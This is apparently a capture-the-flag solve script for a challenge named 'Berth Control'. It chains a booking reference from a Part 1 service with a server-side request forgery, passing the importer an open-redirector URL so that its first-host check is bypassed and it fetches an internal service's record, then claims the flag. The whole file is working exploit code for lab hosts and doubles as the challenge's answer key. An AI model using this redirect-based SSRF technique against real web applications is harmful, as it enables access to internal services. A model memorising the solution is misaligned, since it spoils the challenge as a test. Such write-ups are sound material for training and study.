#!/usr/bin/env python3
"""Solve Berth Control: carry the Part 1 booking reference, SSRF via the open
redirector to the internal berth record, then claim it for the flag.

Usage: solve.py [BERTH_CONTROL_BASE] [--part1-base URL] [--booking-ref BK-...]
The booking reference comes from Container Says This Side Up (Part 1); by
default we fetch it from the Part 1 service, but you can pass it directly.
"""

import argparse
import json
from urllib.parse import quote
from urllib.request import Request, urlopen


def request(base, path, *, payload=None, headers=None):
    body = None if payload is None else json.dumps(payload).encode()
    hdrs = {"Accept": "application/json", **(headers or {})}
    if body is not None:
        hdrs["Content-Type"] = "application/json"
    with urlopen(
        Request(base.rstrip("/") + path, data=body, headers=hdrs), timeout=5
    ) as response:
        return json.loads(response.read())


def booking_ref_from_part1(part1):
    manifest = request(part1, "/manifest", headers={"Accept": "application/json"})
    return manifest["_sealed_booking_ref"]


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base", nargs="?", default="http://127.0.0.1:22011")
    parser.add_argument("--part1-base", default="http://127.0.0.1:22010")
    parser.add_argument("--booking-ref")
    args = parser.parse_args()

    booking_ref = args.booking_ref or booking_ref_from_part1(args.part1_base)
    print("booking ref:", booking_ref)

    # The importer validates only the first host. Hand it the public redirector
    # and let it bounce the request to the internal berth-api service.
    target = "http://berth-api:8080/berths/42"
    redirect = "http://public.afterlight.local:8080/redirect?next=" + quote(
        target, safe=""
    )
    record = request(
        args.base,
        "/import?src=" + quote(redirect, safe=""),
        headers={"X-Booking-Ref": booking_ref},
    )
    print("imported record:", record["release_record"])

    result = request(
        args.base, "/claim", payload={"release_record": record["release_record"]}
    )
    print(result["flag"])


if __name__ == "__main__":
    main()
